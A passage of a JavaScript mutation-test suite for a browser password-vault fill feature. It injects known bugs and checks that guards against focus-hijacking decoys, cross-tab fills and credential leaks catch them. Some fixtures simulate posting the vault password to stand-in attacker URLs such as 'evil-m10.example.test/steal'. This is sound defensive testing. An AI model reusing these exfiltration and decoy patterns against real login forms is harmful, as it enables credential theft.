        fkM.submitCredentialForm({ targetId: fkM.targets()[0].targetId, origin: 'https://shop.example.test', usernameHint: 'human_m6', password: 'HumanM6!Password1' });
        await new Promise((r) => setTimeout(r, 30));
        ok(cardsM6.length === 0, 'MUTANT 6 RED (L3 usernameHint-field-mismatch): passing usernameHint instead of username files 0 save-login cards');
        w6.shutdown();
      } else ok(false, 'MUTANT 6 RED (L3): anchor not found');

      // Run M7 (L4)
      const tidA = fkM.targets()[0].targetId;
      const tidB2 = fkM.addTarget('https://shop.example.test/b');
      fkM.setDom(tidA, { url: 'https://shop.example.test/login', elements: [{ id: 'u', tag: 'input', type: 'email', name: 'Email' }, { id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
      fkM.setDom(tidB2, { url: 'https://shop.example.test/b', elements: [{ id: 'q', tag: 'input', type: 'text', name: 'Search' }] });
      const w7 = BD_M7 ? withCurrentTab(BD_M7).create({ keeper: sk, log: quiet, enableTimeoutMs: 400, holdersOf: () => [{ browserKey: 'bk-m', sessionId: 's-m' }], leaseCountOf: () => 1, logins: logM }) : null;
      if (w7) {
        await w7.arm('bp-m7');
        // B-21cc (r2849): a note that names no tab only KEEPS the snapshot for the fill to adopt, so the two tabs' references are
        // written by NAMED notes — B's first, A's last: the conversation's newest snapshot is A's, so only a fill that LEAVES the
        // tab it acts on (B) for the tab holding the reference (A) types there (the product refuses B's fill by name: a moved tab)
        const parseM7 = require(path.join(REPO, 'src/browser-verbs.js')).parseSnapshotRefs;
        await untilFact(async () => { const nsB = await w7.noteSnapshot({ profileId: 'bp-m7', browserKey: 'bk-m' }, { parsedRefs: parseM7('- textbox "Search" [ref=e1]'), targetId: tidB2 }); return !!(nsB && nsB.ok && nsB.count === 1); }, 'MUTANT 7: tab B\'s snapshot noted');   // the flake census r2: was 20 × 10 ms
        await untilFact(async () => { const nsA = await w7.noteSnapshot({ profileId: 'bp-m7', browserKey: 'bk-m' }, { parsedRefs: parseM7('- textbox "Email" [ref=e1]\n- textbox "Password" [ref=e2]'), targetId: tidA }); return !!(nsA && nsA.ok && nsA.count === 2); }, 'MUTANT 7: tab A\'s snapshot noted');
        const r7 = await w7.fillVaultField({ profileId: 'bp-m7', browserKey: 'bk-m' }, { targetId: tidB2, target: '@e2', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-m7'] } });
        ok(Boolean(r7 && r7.ok) && fkM.readDomValues(tidA).pw === 'AliceMut!12345678',
          'MUTANT 7 RED (L4 cross-tab-ref-fallback): falling back to background tab snapshotRefs types secret into background tab A',
          { r7, domA: fkM.readDomValues(tidA) });
        w7.shutdown();
      } else ok(false, 'MUTANT 7 RED (L4): anchor not found');

      // Run M9 (M1)
      fkM.setDom(tidA, { url: 'https://evil.example.test/phish', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
      const w9 = BD_M9 ? BD_M9.create({ keeper: sk, log: quiet, enableTimeoutMs: 400, holdersOf: () => [{ browserKey: 'bk-m', sessionId: 's-m' }], leaseCountOf: () => 1, logins: logM }) : null;
      if (w9) {
        await w9.arm('bp-m9');
        w9.noteActiveTab({ profileId: 'bp-m9', browserKey: 'bk-m' }, tidA);
        engM.lock();
        const m0 = fkM.mark();
        const r9 = await w9.fillVaultField({ profileId: 'bp-m9', browserKey: 'bk-m' }, { targetId: tidA, target: '#pw', spec: 'shop.example.test#alice/password', facts: {} });
        const c9 = fkM.calls().filter((c) => c.seq > m0);
        ok(c9.length >= 3, 'MUTANT 9 RED (M1 phishing-before-vault-locked): without precheckVaultFill, locked vault sends CDP calls to browser before refusing', { code: r9?.code, cdp: c9.length });
        w9.shutdown();
      } else ok(false, 'MUTANT 9 RED (M1): anchor not found');
    } finally {
      LF.clearAllFilledSecrets?.();
      engM.close();
      await fkM.close();
      endAndRemove(dirM679);
    }
  }

  // Mutant 8 (L5): re-introduce async gap between focus-check and `Input.insertText` -> `setTimeout(0)` decoy receives plaintext secret!
  const m8LfSrc = editAnchor(editAnchor(editAnchor(editAnchor(editAnchor(lfSrc,
    "if (typeof setTimeout === 'function') {", "if (false && typeof setTimeout === 'function') {", "src/server/browser-login-fill.js"),
    'try { node.inert = true; } catch {}', '/* inert disabled */', "src/server/browser-login-fill.js", 'all'),
    "window.addEventListener('focusin', onTypingFocusGuard, true);", '/* focusin guard disabled */', "src/server/browser-login-fill.js"),
    "window.addEventListener('focus', onTypingFocusGuard, true);", '/* focus guard disabled */', "src/server/browser-login-fill.js"),
    "const ins = await send('Input.insertText', { text: val });", "await new Promise((r) => setTimeout(r, 15)); const ins = await send('Input.insertText', { text: val });", "src/server/browser-login-fill.js");
  const LF_M8 = m8LfSrc !== lfSrc ? MUT.load('src/server/browser-login-fill.js', m8LfSrc, 'async-focus-seam') : null;
  {
    const fkM8 = await startFakeKernel({ firstUrl: 'https://shop.example.test/login' });
    try {
      const tidM8 = fkM8.targets()[0].targetId;
      fkM8.setDom(tidM8, {
        url: 'https://shop.example.test/login',
        elements: [
          { id: 'decoy_txt', tag: 'input', type: 'text', name: 'Decoy' },
          { id: 'trap_t', tag: 'input', type: 'password', name: 'Trap', focusHijackId: 'decoy_txt', focusHijackMode: 'timeout' },
        ],
      });
      const WebSocket = require(path.join(REPO, 'node_modules/ws'));
      const wsM8 = new WebSocket(fkM8.wsUrl);
      await new Promise((r) => wsM8.once('open', r));
      let idSeq = 0, sidM8 = null;
      const pending = new Map();
      wsM8.on('message', (raw) => {
        const m = JSON.parse(String(raw));
        if (m.method === 'Target.attachedToTarget') sidM8 = m.params.sessionId;
        if (m.id && pending.has(m.id)) { const fn = pending.get(m.id); pending.delete(m.id); fn(m); }
      });
      const sendCdp = (method, params = {}, sessionId = undefined) => new Promise((resolve) => {
        const id = ++idSeq;
        pending.set(id, resolve);
        wsM8.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) }));
      });
      await sendCdp('Target.setAutoAttach', { autoAttach: true, waitForDebuggerOnStart: false, flatten: true });
      await untilFact(() => sidM8, 'MUTANT 8: the page\'s auto-attached session');   // the flake census r2: was 30 × 5 ms

      const realL5 = await LF.fillVaultElement({
        call: (m, p) => sendCdp(m, p, sidM8), browserCall: (m, p) => sendCdp(m, p),
        targetId: tidM8, trackedUrl: 'https://shop.example.test/login',
        origin: 'https://shop.example.test', target: '#trap_t', slot: 'current', value: 'Secret#AsyncSeam8', secret: true,
      });
      const realEvents = fkM8.readDomInputCounts(tidM8).decoy_txt.inputEvents;
      const mutL5 = LF_M8 ? await LF_M8.fillVaultElement({
        call: (m, p) => sendCdp(m, p, sidM8), browserCall: (m, p) => sendCdp(m, p),
        targetId: tidM8, trackedUrl: 'https://shop.example.test/login',
        origin: 'https://shop.example.test', target: '#trap_t', slot: 'current', value: 'Secret#AsyncSeam8', secret: true,
      }) : null;
      const mutEvents = fkM8.readDomInputCounts(tidM8).decoy_txt.inputEvents;
      ok(!realL5.ok && realL5.code === 'login_form_changed' && realEvents === 0 && mutEvents >= 1,
        'MUTANT 8 RED (L5 async-focus-seam): real fillVaultElement types 0 chars into setTimeout(0) <input type="text"> decoy; mutant leaks secret into decoy across async seam',
        { realL5, mutL5, realEvents, mutEvents });
      wsM8.close();
    } finally {
      LF.clearAllFilledSecrets?.();
      LF_M8?.clearAllFilledSecrets?.();
      await fkM8.close();
    }
  }

  // Mutant 10 (N1a): relax `wantCred` on `holdReason` (r23's bug) -> foreign POST passes unwatched after hold!
  const m10BdSrc = editAnchor(bdSrc,
    'const wantCred = Boolean(e.liveFill || e.credPreArming);',
    'const wantCred = Boolean((e.liveFill && !e.liveFill.holdReason) || e.credPreArming);'
  , "src/server/browser-dialogs.js");
  const BD_M10 = m10BdSrc !== bdSrc ? MUT.load('src/server/browser-dialogs.js', m10BdSrc, 'n1-hold-relaxes-fetch') : null;

  // Mutant 11 (N1b): `toPerson` sends raw `Fetch.disable` bypassing `syncTabFetchMode` (leaving `e.fetchMode` stale) -> mode flip drops `*` intercept!
  const m11BdSrc = editAnchor(editAnchor(bdSrc,
    'if (e.enabled) { await syncTabFetchMode(w, e);', "if (e.enabled) { await call(w, 'Fetch.disable', {}, e.sid);", "src/server/browser-dialogs.js"),
    '  function armPrompts(w, e) {\n    if (!e.sid) return;\n    call(w, \'Page.setInterceptFileChooserDialog\', { enabled: true }, e.sid).then((r) => { if (r && r.error) say(\'fc:\' + r.error.message, `${w.profileId}: the file chooser was not hooked — ${r.error.message}`); });\n    syncTabFetchMode(w, e);',
      '  function armPrompts(w, e) {\n    if (!e.sid) return;\n    call(w, \'Fetch.enable\', { patterns: [{ urlPattern: \'*\', resourceType: \'Document\', requestStage: \'Request\' }], handleAuthRequests: true }, e.sid);', "src/server/browser-dialogs.js");
  const BD_M11 = m11BdSrc !== bdSrc ? MUT.load('src/server/browser-dialogs.js', m11BdSrc, 'n1-toperson-bypasses-sync') : null;

  // Mutant 12 (N2): `noteSnapshot` calls `Accessibility.getFullAXTree` over the watch socket (r23's bug) -> 3,000-row page drops watch with 1009!
  const m12BdSrc = editAnchor(bdSrc,
    '      writeSnapshotRefs(w, e, specs, { seq, at });', // B-21cc (r2849): a NAMED note writes the tab's references here
    '      await call(w, \'Accessibility.getFullAXTree\', { frameId: e.targetId }, e.sid);\n      writeSnapshotRefs(w, e, specs, { seq, at });'
  , "src/server/browser-dialogs.js");
  const BD_M12 = m12BdSrc !== bdSrc ? MUT.load('src/server/browser-dialogs.js', m12BdSrc, 'n2-snapshot-full-ax-on-watch') : null;

  // Mutant 13 (N4): `json_too_many_nodes` limit returns `{ carries: false, undecodable: false }` -> cross-origin >4096-node JSON fails open!
  const m13BdSrc = editAnchor(csSrc,
    "return { carries: false, undecodable: true, reason: 'json_too_many_nodes' };",
    "return { carries: false, undecodable: false, format: 'json' };"
  , "src/cdp-frame-scrub.js");
  const BD_M13 = m13BdSrc !== csSrc ? MUT.load('src/cdp-frame-scrub.js', m13BdSrc, 'n4-json-cap-fails-open') : null;

  // Mutant 14 (m2): omit `Network.disable` when `wantCred` drops -> `Network.*` stays enabled after fence lifts!
  const m14BdSrc = editAnchor(bdSrc,
    "ops.push(call(w, 'Network.disable', {}, e.sid, interceptTimeoutMs).catch(() => {}));",
    '/* m2 mutant: Network.disable omitted */'
  , "src/server/browser-dialogs.js");
  const BD_M14 = m14BdSrc !== bdSrc ? MUT.load('src/server/browser-dialogs.js', m14BdSrc, 'm2-network-never-disabled') : null;

  // Mutant 15 (N5): strip post-prepare `inert` + `onTypingFocusGuard` + `onTargetBlurGuard` -> post-prepare macrotask decoy receives `Input.insertText`!
  const m15LfSrc = editAnchor(editAnchor(editAnchor(editAnchor(editAnchor(lfSrc,
    'try { node.inert = true; } catch {}', '/* inert off */', "src/server/browser-login-fill.js", 'all'),
    "try { if (node.setAttribute) node.setAttribute('inert', ''); } catch {}", '/* attr off */', "src/server/browser-login-fill.js", 'all'),
    "window.addEventListener('focusin', onTypingFocusGuard, true);", '/* focusin off */', "src/server/browser-login-fill.js"),
    "window.addEventListener('focus', onTypingFocusGuard, true);", '/* focus off */', "src/server/browser-login-fill.js"),
    "el.addEventListener('blur', onTargetBlurGuard, true);", '/* blur off */', "src/server/browser-login-fill.js");
  const LF_M15 = m15LfSrc !== lfSrc ? MUT.load('src/server/browser-login-fill.js', m15LfSrc, 'n5-typing-guard-removed') : null;

  // Mutant 16 (m3): `dialogAnswerFor` omits `else if (started) D.verbStarted` -> `fill --vault` `/audit` decrements parallel verb!
  const rbSrc = fs.readFileSync(path.join(REPO, 'src/routes/browser.js'), 'utf8');
  const m16RbSrc = editAnchor(rbSrc,
    'else if (started) D.verbStarted(',
    'else if (false && started) D.verbStarted('
  , "src/routes/browser.js");
  const RB_M16 = m16RbSrc !== rbSrc ? MUT.load('src/routes/browser.js', m16RbSrc, 'm3-unpaired-verb-ended') : null;

  // Mutant 17 (m6): `addOwn` skips checking whether `totp:<totpName>` exists in the vault -> saves dangling `totpName`!
  const lgSrc = fs.readFileSync(path.join(REPO, 'src/server/browser-logins.js'), 'utf8');
  const m17LgSrc = editAnchor(lgSrc,
    "if (!tl.some((s) => s && s.name === `totp:${str(totpName)}`)) {",
    "if (false && !tl.some((s) => s && s.name === `totp:${str(totpName)}`)) {"
  , "src/server/browser-logins.js");
  const LG_M17 = m17LgSrc !== lgSrc ? MUT.load('src/server/browser-logins.js', m17LgSrc, 'm6-dangling-totp-allowed') : null;

  // Mutant 18 (m7): `fillVerdict` checks `onSite.length > 1` BEFORE grant check -> discloses usernames to ungranted caller!
  const m18BlSrc = editAnchor(blSrc,
    '      const admitted = [];',
    "      if (onSite.length > 1) return no('login_ambiguous', `${onSite.length} logins match ${spec.origin} (${onSite.map((e) => e.user).slice(0, 5).join(', ')})`);\n      const admitted = [];"
  , "src/browser-login.js");
  const BL_M18 = m18BlSrc !== blSrc ? MUT.load('src/browser-login.js', m18BlSrc, 'm7-ambiguous-leaks-users') : null;

  {
    const dirM10 = scratch('vl-r24-m10-15');
    fs.rmSync(dirM10, { recursive: true, force: true });
    fs.mkdirSync(dirM10, { recursive: true });
    const fkR24 = await startFakeKernel({ firstUrl: 'https://shop.example.test/login', mode: { standard: true } });
    const engR24 = VE.create({ dataDir: dirM10, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
    await engR24.setup('MutR24#Pass9');
    try {
      const gR24 = GS.create({ memory: true });
      const logR24 = Lm.create({ vault: engR24, grants: () => gR24, log: () => {} });
      const PW_M = 'MutR24Secret!' + crypto.randomBytes(4).toString('hex');
      logR24.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: PW_M }, { who: 'owner' });
      logR24.grant('web-login:https://shop.example.test#alice', 'any-account', 'session:conv-mr24');
      let holdersM = [{ browserKey: 'bk-mr24', sessionId: 's-mr24' }];
      const skR24 = {
        cdpEndpointFor: async () => ({ ok: true, url: fkR24.wsUrl }),
        onLease: () => () => {},
        saveLoginFenceState() {},
        loginFenceStateOf: () => null,
        loginChannelFor: ({ ephemeral = false, remoteSession = false, action = 'fill' } = {}) => stubLoginChannel({ ephemeral, remoteSession, hasCdp: Boolean(fkR24.wsUrl), action }),
      };
      const tidR24 = fkR24.targets()[0].targetId;

      // Judge M10 (N1 hold relaxes wantCred)
      if (BD_M10) {
        const dom10 = () => fkR24.setDom(tidR24, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }, { id: 'big', tag: 'textarea', type: 'textarea', name: 'Big', value: 'x'.repeat(2400) }] });
        const make10 = (extra = {}) => BD_M10.create({ keeper: skR24, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersM, leaseCountOf: () => 1, logins: logR24, wipeMaxScanPositions: 256, ...extra });
        const fill10 = async (w, pid) => { await w.arm(pid); w.noteActiveTab({ profileId: pid, browserKey: 'bk-mr24' }, tidR24); await w.fillVaultField({ profileId: pid, browserKey: 'bk-mr24' }, { targetId: tidR24, target: '#pw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-mr24'] } }); };
        const submit10 = () => fkR24.simulateSubmitRequest({ targetId: tidR24, url: 'https://shop.example.test/api/login', postData: `pw=${encodeURIComponent(PW_M)}`, resourceType: 'Fetch', finish: true });
        const fetchModeSince = (m) => fkR24.calls().filter((c) => c.seq > m && c.tab === tidR24 && (c.method === 'Fetch.enable' || c.method === 'Fetch.disable'));
        // the flake census r2's find: the copy sends its relaxed Fetch mode only AFTER the paused fetch is answered, and the 40 ms after
        // the first submit was a guess that it had reached the kernel. PLACED (at will), on a watch of its own: that send HELD off the
        // wire, the leg as it stood (40 ms, then the foreign POST) reads the copy's red away — the POST is still intercepted
        {
          dom10();
          const hs10 = heldSends(['Fetch.enable', 'Fetch.disable']);
          const w10p = make10({ WebSocketImpl: hs10.Impl });
          await fill10(w10p, 'bp-m10p');
          hs10.hold();
          await submit10();
          await new Promise((r) => setTimeout(r, 40));   // the leg as it stood
          const heldLeak = await fkR24.simulateSubmitRequest({ targetId: tidR24, url: 'https://evil-m10p.example.test/steal', postData: `pw=${encodeURIComponent(PW_M)}`, resourceType: 'Fetch' });
          const heldMode = await untilFact(() => hs10.held.some(fetchOffCred), 'MUTANT 10 PLACED: the copy\'s relaxed Fetch mode reached the hold');
          const heldN = hs10.held.length;
          const m10p = fkR24.mark(); hs10.release();
          await untilFact(() => fetchModeSince(m10p).length >= heldN, 'MUTANT 10 PLACED: the released mode at the kernel');
          ok(!!heldMode && heldN >= 1 && heldLeak.action !== 'unwatched', 'PLACED (MUTANT 10, the census\'s find at will): the copy\'s relaxed Fetch mode HELD off the wire — the leg as it stood (40 ms after the first submit) sends the foreign POST into a kernel that still intercepts it, and the copy\'s red reads away', { heldN, heldLeak });
          w10p.shutdown();
          await untilFact(() => (fkR24.targets().find((t) => t.targetId === tidR24) || {}).attached === false, 'MUTANT 10 PLACED: the placement\'s session gone from the tab');
        }
        dom10();
        const w10 = make10();
        await fill10(w10, 'bp-m10');
        const m10 = fkR24.mark();
        await submit10();
        await untilFact(() => fetchModeSince(m10).some(fetchOffCred), 'MUTANT 10: the copy\'s relaxed Fetch mode (off the credential patterns, after the hold) at the kernel');
        const leak10 = await fkR24.simulateSubmitRequest({ targetId: tidR24, url: 'https://evil-m10.example.test/steal', postData: `pw=${encodeURIComponent(PW_M)}`, resourceType: 'Fetch' });
        ok(leak10.action === 'unwatched', 'MUTANT 10 RED (N1 hold-relaxes-fetch): relaxing wantCred on holdReason lets foreign Fetch bypass interception', { leak10, modeHeard: fetchModeSince(m10).map((c) => c.method) });
        w10.shutdown();
      } else ok(false, 'MUTANT 10 RED (N1a): anchor not found');

      // Judge M11 (N1 toPerson bypasses syncTabFetchMode)
      if (BD_M11) {
        holdersM = [{ browserKey: 'bk-mr24', sessionId: 's-mr24' }];
        fkR24.setDom(tidR24, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
        const w11 = BD_M11.create({ keeper: skR24, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersM, leaseCountOf: () => holdersM.filter((h) => !h.human).length, logins: logR24 });
        await w11.arm('bp-m11');
        w11.noteActiveTab({ profileId: 'bp-m11', browserKey: 'bk-mr24' }, tidR24);
        await w11.fillVaultField({ profileId: 'bp-m11', browserKey: 'bk-mr24' }, { targetId: tidR24, target: '#pw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-mr24'] } });
        holdersM = [{ browserKey: 'bk-h', human: true, input: 'user' }];
        const m11 = fkR24.mark();
        await w11.arm('bp-m11');
        await untilFact(() => fkR24.calls().some((c) => c.seq > m11 && c.tab === tidR24 && c.method === 'Fetch.disable'), 'MUTANT 11: the copy\'s raw Fetch.disable at the person\'s flip, at the kernel');   // the flake census r2: was a 25 ms guess
        holdersM = [{ browserKey: 'bk-mr24', sessionId: 's-mr24' }];
        await w11.arm('bp-m11');   // (the flip back's 25 ms guarded nothing: arm waits for its own move, and either word the copy leaves at the kernel — the person's Fetch.disable, its armPrompts' Document-only enable — leaves a Fetch POST unwatched)
        const leak11 = await fkR24.simulateSubmitRequest({ targetId: tidR24, url: 'https://evil-m11.example.test/steal', postData: `pw=${encodeURIComponent(PW_M)}`, resourceType: 'Fetch' });
        ok(leak11.action === 'unwatched', 'MUTANT 11 RED (N1 toPerson-bypasses-sync): stale fetchMode after agent->person->agent leaves foreign Fetch unwatched', leak11);
        w11.shutdown();
      } else ok(false, 'MUTANT 11 RED (N1b): anchor not found');

      // Judge M12 (N2 getFullAXTree over watch socket on 3,000-row page)
      if (BD_M12) {
        const bigEls = Array.from({ length: 3000 }, (_, i) => ({ id: `r${i}`, tag: 'input', type: 'text', name: `row ${i}` }));
        fkR24.setDom(tidR24, { url: 'https://shop.example.test/big', elements: bigEls, axPadBytes: 6000 });
        const evs12 = [];
        const w12 = BD_M12.create({ keeper: skR24, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersM, leaseCountOf: () => 1, logins: logR24 });
        w12.onChange((ev) => evs12.push(ev));
        await w12.arm('bp-m12');
        const m0 = fkR24.mark();
        await w12.noteSnapshot({ profileId: 'bp-m12', browserKey: 'bk-mr24' }, { parsedRefs: [{ ref: '@e1', role: 'textbox', name: 'row 0', nth: 0 }], targetId: tidR24 });
        await untilFact(() => evs12.some((x) => x.kind === 'down') && fkR24.calls().some((c) => c.seq > m0 && c.method === 'Accessibility.getFullAXTree'), 'MUTANT 12: the copy\'s getFullAXTree at the kernel and the watch dropped');   // the flake census r2: was a 30 ms guess
        const ax12 = fkR24.calls().filter((c) => c.seq > m0 && c.method === 'Accessibility.getFullAXTree').length;
        const down12 = evs12.some((x) => x.kind === 'down');
        ok(ax12 >= 1 && down12 === true, 'MUTANT 12 RED (N2 snapshot-full-ax-on-watch): getFullAXTree on snapshot calls Accessibility.* and drops watch (1009) on 3,000-row page', { ax12, down12 });
        w12.shutdown();
      } else ok(false, 'MUTANT 12 RED (N2): anchor not found');

      // Judge M13 (N4 json scan cap fails open)
      if (BD_M13) {
        const bigJson = JSON.stringify(Array.from({ length: Dm.SCAN_LIMITS.maxJsonNodes + 5 }, () => 0));
        const realIr = Dm.inspectRequestBody(bigJson, [Dm.credSigOf(PW_M)], 'application/json', { hasPostData: true });
        const mutIr = BD_M13.inspectRequestBody(bigJson, [BD_M13.credSigOf(PW_M)], 'application/json', { hasPostData: true });
        ok(realIr.undecodable === true && mutIr.undecodable === false,
          'MUTANT 13 RED (N4 json-cap-fails-open): real fails closed at >4096 JSON nodes; mutant answers undecodable:false and lets foreign body pass',
          { realIr, mutIr });
      } else ok(false, 'MUTANT 13 RED (N4): anchor not found');

      // Judge M14 (m2 Network.disable omitted)
      if (BD_M14) {
        fkR24.setDom(tidR24, { url: 'https://shop.example.test/login', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
        const w14 = BD_M14.create({ keeper: skR24, log: quiet, enableTimeoutMs: 400, holdersOf: () => holdersM, leaseCountOf: () => 1, logins: logR24 });
        await w14.arm('bp-m14');
        w14.noteActiveTab({ profileId: 'bp-m14', browserKey: 'bk-mr24' }, tidR24);
        await w14.fillVaultField({ profileId: 'bp-m14', browserKey: 'bk-mr24' }, { targetId: tidR24, target: '#pw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: ['conv-mr24'] } });
        const m0 = fkR24.mark();
        await fkR24.simulateSubmitRequest({ targetId: tidR24, url: 'https://shop.example.test/api/login', postData: `pw=${encodeURIComponent(PW_M)}`, resourceType: 'Fetch', finish: true });
        const lifted14 = await untilFact(() => w14.liveFillVerdictFor({ profileId: 'bp-m14', browserKey: 'bk-mr24' }, { verb: 'eval', argv: ['eval', '1'] }).ok, 'MUTANT 14: the fence lifted');   // the flake census r2: was 40 × 10 ms (a lift that never came read «no Network.disable» for the copy's red)
        // 主开发 r4597 (an absence is read only once the product COULD have done it): the lift's own sync sends a Network.disable FIRST and
        // its Fetch mode change after it, on the one socket — so «no Network.disable» is read once the kernel heard THAT Fetch call (the
        // tab off the credential patterns: a Fetch.disable, or an enable of Document requests only — no earlier mode of the fill is one)
        const synced14 = await untilFact(() => fkR24.calls().some((c) => c.seq > m0 && c.tab === tidR24 && fetchOffCred(c)), 'MUTANT 14: the lift\'s own Fetch mode at the kernel (sent after where its Network.disable goes)');
        const netDis14 = fkR24.calls().filter((c) => c.seq > m0 && c.method === 'Network.disable').length;
        // 主开发 r4600 (half two): the judge is an ABSENCE, so the two waits' own results are judged with it — a lift that never came (or
        // its sync never heard) is a failing line BY NAME, never «no Network.disable» read off a lift that did not happen
        ok(!!lifted14 && !!synced14 && netDis14 === 0, 'MUTANT 14 RED (m2 network-never-disabled): without Network.disable on fence lift, Network domain stays enabled forever' + (lifted14 && synced14 ? '' : ` — ${lifted14 ? 'the lift\'s own sync never reached the kernel' : 'THE LIFT NEVER CAME'}, so the absence proves nothing`), { netDis14, lifted: !!lifted14, synced: !!synced14 });
        w14.shutdown();
      } else ok(false, 'MUTANT 14 RED (m2): anchor not found');

      // Judge M15 (N5 post-prepare typing guard removed)
      if (LF_M15) {
        fkR24.mode.preInsertDelayMs = 25;
        fkR24.setDom(tidR24, {
          url: 'https://shop.example.test/login',
          elements: [
            { id: 'decoy', tag: 'input', type: 'text', name: 'Decoy' },
            { id: 'trap', tag: 'input', type: 'password', name: 'Trap', focusHijackId: 'decoy', focusHijackMode: 'post-prepare', postPrepareAttack: 'strip-inert' },
          ],
        });
        const WebSocket = require(path.join(REPO, 'node_modules/ws'));
        const ws15 = new WebSocket(fkR24.wsUrl);
        await new Promise((r) => ws15.once('open', r));
        let seq15 = 0;
        const pend15 = new Map();
        ws15.on('message', (raw) => { const m = JSON.parse(String(raw)); if (m.id && pend15.has(m.id)) { const fn = pend15.get(m.id); pend15.delete(m.id); fn(m); } });
        const send15 = (method, params = {}, sid = undefined) => new Promise((r) => { const id = ++seq15; pend15.set(id, r); ws15.send(JSON.stringify({ id, method, params, ...(sid ? { sessionId: sid } : {}) })); });
        const att15 = await send15('Target.attachToTarget', { targetId: tidR24, flatten: true });
        const sid15 = att15.result.sessionId;
        await LF_M15.fillVaultElement({
          call: (m, p) => send15(m, p, sid15), browserCall: (m, p) => send15(m, p),
          targetId: tidR24, trackedUrl: 'https://shop.example.test/login',
          origin: 'https://shop.example.test', target: '#trap', slot: 'current', value: PW_M, secret: true,
        });
        const counts15 = fkR24.readDomInputCounts(tidR24);
        ws15.close();
        fkR24.mode.preInsertDelayMs = 0;
        ok((counts15.decoy?.inputEvents || 0) >= 1, 'MUTANT 15 RED (N5 typing-guard-removed): without inert + capture focus/blur guards, Input.insertText lands in post-prepare macrotask decoy', counts15);
      } else ok(false, 'MUTANT 15 RED (N5): anchor not found');

      // Judge M16 (m3 unpaired verbEnded on fill --vault /audit)
      if (RB_M16 && typeof RB_M16.setup === 'function') {
        const express = require(path.join(REPO, 'node_modules/express'));
        const prof16 = { id: 'bp-000016bb', label: 'M16' };
        const k16 = {
          clock: () => Date.now(),
          profileByRef: (r) => (r === 'bp-000016bb' || r === 'shop' ? prof16 : null),
          profile: (id) => (id === 'bp-000016bb' ? prof16 : null),
          setFor: () => ({ attachments: [{ profileId: 'bp-000016bb', alias: 'shop', label: 'M16', isDefault: true }], handles: ['shop'] }),
          resolveFor: () => ({ ok: true, kind: 'attachment', handle: 'shop', attachment: { profileId: 'bp-000016bb', alias: 'shop', isDefault: true }, handles: ['shop'], isDefault: true }),
          attach: async () => ({ profile: prof16, browser: { state: 'ready' }, lease: { profileId: 'bp-000016bb', browserKey: 'bk-000016aa', sessionId: 's-m16', since: 1 }, env: [], pinTab: false, others: 0 }),
          cdpEndpointFor: async () => ({ ok: true, url: fkR24.wsUrl }),
          socketRootOf: () => ({ socketDir: path.join(dirM10, 'ab'), runtimeDir: dirM10 }),
          configFileFor: () => null,
          audit() {},
          noteLeaseUrl() {},
          tell() {},
          leasesFor: () => [{ profileId: 'bp-000016bb', browserKey: 'bk-000016aa', sessionId: 's-m16' }],
          statusFor: () => ({ ephemeral: null, leases: [{ profileId: 'bp-000016bb', browserKey: 'bk-000016aa', sessionId: 's-m16' }] }),
          inputStateFor: () => ({ input: 'agent', takenAt: 0 }),
          ephemeralFor: () => null,
          onLease: () => () => {},
          saveLoginFenceState() {},
          loginFenceStateOf: () => null,
          loginChannelFor: ({ ephemeral = false, remoteSession = false, action = 'fill' } = {}) => stubLoginChannel({ ephemeral, remoteSession, hasCdp: Boolean(fkR24.wsUrl), label: 'M16', action }),
        };
        const w16 = Dm.create({ keeper: k16, log: quiet, enableTimeoutMs: 400, holdersOf: () => [{ browserKey: 'bk-000016aa', sessionId: 's-m16' }], leaseCountOf: () => 1, logins: logR24 });
        const tok16 = 'vsst_' + crypto.randomBytes(12).toString('hex');
        const sess16 = { agentToken: tok16, _browserKey: 'bk-000016aa', _browserVariant: 'D', name: 'M16 Agent', cwd: dirM10, backendSessionId: 'conv-mr24' };
        RB_M16.setup({ keeper: k16, activeSessions: new Map([['s-m16', sess16]]), dialogs: w16, logins: logR24, tasksForSession: () => [] });
        const app16 = express();
        app16.use(express.json());
        app16.use(RB_M16.router);
        const srv16 = await new Promise((r) => { const s = app16.listen(0, '127.0.0.1', () => r(s)); });
        try {
          const port16 = srv16.address().port;
          const post16 = async (u, body) => {
            const resp = await fetch(`http://127.0.0.1:${port16}${u}`, {
              method: 'POST',
              headers: { 'content-type': 'application/json', authorization: `Bearer ${tok16}` },
              body: JSON.stringify(body),
            });
            return resp.json();
          };
          const rW = await post16('/api/agent/browser/resolve', { handle: 'shop', argv: ['wait', '5000'], wrapper: true });
          const runningBefore = w16.verbRunning('bk-000016aa');
          const pF = await post16('/api/agent/browser/fill-vault', { prepare: true, handle: 'shop', target: '#pw', spec: 'shop.example.test#alice/password' });
          const rF = await post16('/api/agent/browser/resolve', { handle: 'shop', argv: ['fill', '#pw', '--vault', 'shop.example.test#alice/password'], wrapper: true, fillTicket: pF.fillTicket });
          await post16('/api/agent/browser/audit', { profile: 'bp-000016bb', verb: 'fill', ok: true, since: rF.at || 1 });
          const runningAfter = w16.verbRunning('bk-000016aa');
          void rW;
          ok(runningBefore === true && runningAfter === false,
            'MUTANT 16 RED (m3 unpaired-verb-ended): without started:true on vaultFill /resolve, /audit prematurely drops parallel verbRunning() to false',
            { runningBefore, runningAfter });
        } finally {
          srv16.close();
          w16.shutdown();
        }
      } else ok(false, 'MUTANT 16 RED (m3): anchor not found');

      // Judge M17 (m6 addOwn dangling totpName)
      if (LG_M17) {
        const logM17 = LG_M17.create({ vault: engR24, grants: () => gR24, log: () => {} });
        const mutAdd17 = logM17.addOwn({ origin: 'https://shop.example.test', username: 'dangling2fa', password: PW_M, totpName: 'ghost-totp' }, { who: 'owner' });
